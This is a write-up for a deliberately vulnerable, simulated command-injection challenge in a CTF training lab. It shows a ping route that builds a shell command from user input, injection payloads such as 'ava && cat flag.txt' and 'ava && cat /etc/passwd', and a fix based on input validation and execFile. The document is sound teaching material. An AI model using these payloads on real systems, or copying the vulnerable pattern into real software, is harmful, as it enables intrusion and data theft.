# CMDI-1 · Command injection in the Ping tool

| | |
|---|---|
| Type | OS command injection (CTF challenge) |
| Page | **Ping** in the sidebar, `/tools/ping` |
| Endpoint | `POST /api/tools/ping` with `{ "host": "..." }` |
| Code | `backend/src/routes/tools.ts` (route marked `CMDI-1`), shell in `backend/src/lib/fakeShell.ts` |
| Flag | `project red team kit works` |

> **Simulated on purpose.** The "shell" is a small interpreter written in TypeScript with a made-up
> filesystem. It never starts a real process, never reads real files, and never reads the server's
> environment variables, so the challenge is safe to deploy on Vercel.

## What the server does
In vulnerable mode it builds the command line by pasting your input in:
```ts
const command = `ping -c 4 ${host}`;
return res.json({ command, ...runShell(command) });
```
The shell then treats `&&`, `||`, `;` and `|` the way `/bin/sh` does, so anything after them runs as
a second command.

## How to solve it
1. Open **Ping** and run `ping ava`, `ping eve` and `ping 127.0.0.1`. Normal results.
2. Run `ping ava && ls`. After the ping output you see a directory listing with `flag.txt`.
3. Run `ping ava && cat flag.txt`. The output ends with `project red team kit works`.

Other things to try: `ava; whoami`, `ava && id`, `nosuchhost || cat flag.txt`, `ava && cat /etc/passwd`.
Commands the shell knows: `ping ls cat pwd whoami id hostname uname echo env true false`.

## Proof
```http
POST /api/tools/ping HTTP/1.1
Content-Type: application/json

{"host":"ping ava && cat flag.txt"}

HTTP/1.1 200 OK
{"command":"ping -c 4 ava && cat flag.txt","output":"PING ava (10.10.0.6) ...\nproject red team kit works\n","exitCode":0}
```

## Fix
Never build a shell command from user input. Validate the input against what a host can look like,
then call the program directly with an argument list (no shell in between):
```ts
if (!/^[A-Za-z0-9][A-Za-z0-9.-]{0,252}$/.test(host)) throw new HttpError(400, "Only a hostname or IP address is allowed");
// real-world equivalent: execFile("ping", ["-c", "4", host])  — not exec(`ping -c 4 ${host}`)
```
With `LAB_MODE=secure` the route does exactly that and answers `400` to `ava && cat flag.txt`.
